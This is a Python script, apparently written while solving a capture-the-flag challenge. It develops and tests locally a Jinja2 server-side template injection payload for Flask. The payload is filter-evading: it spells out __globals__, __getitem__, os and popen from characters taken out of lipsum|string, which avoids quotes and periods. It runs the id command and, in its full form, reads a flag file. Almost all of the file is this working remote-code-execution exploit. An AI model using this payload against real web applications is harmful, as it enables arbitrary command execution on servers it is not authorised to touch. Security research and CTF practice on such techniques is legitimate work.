#!/usr/bin/env python3
"""Test the SSTI payload locally"""
from flask import Flask, render_template_string

app = Flask(__name__)

# Test SSTI payloads without quotes or periods
payloads = [
    # Basic test - check if lipsum string contains expected chars
    "{%set p=lipsum|string%}{{p}}",
    "{%set p=lipsum|string%}{{p[18]}}",  # Should be _
    "{%set b=bool|string%}{{b}}",
    "{%set b=bool|string%}{{b[8]}}",  # Should be b
    "{%set d=dict|string%}{{d}}",
    "{%set d=dict|string%}{{d[8]}}",  # Should be d
]

with app.app_context():
    print("Testing SSTI payloads:\n")
    for payload in payloads:
        try:
            result = render_template_string(payload)
            print(f"Payload: {payload[:60]}...")
            print(f"Result: {result[:200]}\n")
        except Exception as e:
            print(f"Payload: {payload[:60]}...")
            print(f"Error: {e}\n")

# Now test the full RCE payload
print("\n=== Testing full RCE payload ===\n")

full_payload = """{%set p=lipsum|string%}{%set b=bool|string%}{%set d=dict|string%}{%set u=p[18]%}{%set gl=u~u~p[10]~p[19]~p[7]~b[8]~p[15]~p[19]~p[27]~u~u%}{%set gi=u~u~p[10]~p[11]~p[5]~p[6]~p[5]~p[11]~p[23]~u~u%}{%set os=p[7]~p[27]%}{%set fi=u~u~p[1]~p[6]~p[19]~p[11]~u~u%}{%set po=p[26]~p[7]~p[26]~p[11]~p[3]%}{%set re=p[14]~p[11]~p[15]~d[8]%}{%set rf=p[14]~p[11]~p[15]~d[8]~p[1]~p[19]~p[15]~p[10]%}{%set sl=(lipsum|attr(gl)|attr(gi)(os)|attr(fi))[0]%}{%set cmd=sl~rf%}{{lipsum|attr(gl)|attr(gi)(os)|attr(po)(cmd)|attr(re)()}}"""

# Let's build and test step by step
print("Building string components...\n")

# lipsum|string example output
test_template = """{%set p=lipsum|string%}
lipsum|string = {{p}}
p[1]=f: {{p[1]}}
p[3]=n: {{p[3]}}
p[5]=t: {{p[5]}}
p[6]=i: {{p[6]}}
p[7]=o: {{p[7]}}
p[10]=g: {{p[10]}}
p[11]=e: {{p[11]}}
p[14]=r: {{p[14]}}
p[15]=a: {{p[15]}}
p[18]=_: {{p[18]}}
p[19]=l: {{p[19]}}
p[23]=m: {{p[23]}}
p[26]=p: {{p[26]}}
p[27]=s: {{p[27]}}
"""

with app.app_context():
    result = render_template_string(test_template)
    print(result)

# Test building __globals__
print("\n=== Building __globals__ ===")
test_globals = """{%set p=lipsum|string%}{%set b=bool|string%}{%set u=p[18]%}{%set gl=u~u~p[10]~p[19]~p[7]~b[8]~p[15]~p[19]~p[27]~u~u%}gl={{gl}}"""

with app.app_context():
    result = render_template_string(test_globals)
    print(result)

# Test accessing globals
print("\n=== Accessing lipsum.__globals__ ===")
test_access = """{%set p=lipsum|string%}{%set b=bool|string%}{%set u=p[18]%}{%set gl=u~u~p[10]~p[19]~p[7]~b[8]~p[15]~p[19]~p[27]~u~u%}{{lipsum|attr(gl)}}"""

with app.app_context():
    result = render_template_string(test_access)
    print(f"Result (truncated): {result[:500]}")

# Test getting os module
print("\n=== Getting os module ===")
test_os = """{%set p=lipsum|string%}{%set b=bool|string%}{%set u=p[18]%}{%set gl=u~u~p[10]~p[19]~p[7]~b[8]~p[15]~p[19]~p[27]~u~u%}{%set gi=u~u~p[10]~p[11]~p[5]~p[6]~p[5]~p[11]~p[23]~u~u%}{%set os=p[7]~p[27]%}os={{os}}, gi={{gi}}, result={{lipsum|attr(gl)|attr(gi)(os)}}"""

with app.app_context():
    result = render_template_string(test_os)
    print(result)

# Test getting __file__ for slash
print("\n=== Getting / from os.__file__ ===")
test_file = """{%set p=lipsum|string%}{%set b=bool|string%}{%set u=p[18]%}{%set gl=u~u~p[10]~p[19]~p[7]~b[8]~p[15]~p[19]~p[27]~u~u%}{%set gi=u~u~p[10]~p[11]~p[5]~p[6]~p[5]~p[11]~p[23]~u~u%}{%set os=p[7]~p[27]%}{%set fi=u~u~p[1]~p[6]~p[19]~p[11]~u~u%}{%set osmod=lipsum|attr(gl)|attr(gi)(os)%}{%set osfile=osmod|attr(fi)%}os.__file__={{osfile}}, first char={{osfile[0]}}"""

with app.app_context():
    result = render_template_string(test_file)
    print(result)

# Test running id command
print("\n=== Running id command ===")
test_id = """{%set p=lipsum|string%}{%set b=bool|string%}{%set d=dict|string%}{%set u=p[18]%}{%set gl=u~u~p[10]~p[19]~p[7]~b[8]~p[15]~p[19]~p[27]~u~u%}{%set gi=u~u~p[10]~p[11]~p[5]~p[6]~p[5]~p[11]~p[23]~u~u%}{%set os=p[7]~p[27]%}{%set po=p[26]~p[7]~p[26]~p[11]~p[3]%}{%set re=p[14]~p[11]~p[15]~d[8]%}{%set cmd=p[6]~d[8]%}id={{cmd}}, popen={{po}}, read={{re}}, result={{lipsum|attr(gl)|attr(gi)(os)|attr(po)(cmd)|attr(re)()}}"""

with app.app_context():
    result = render_template_string(test_id)
    print(result)
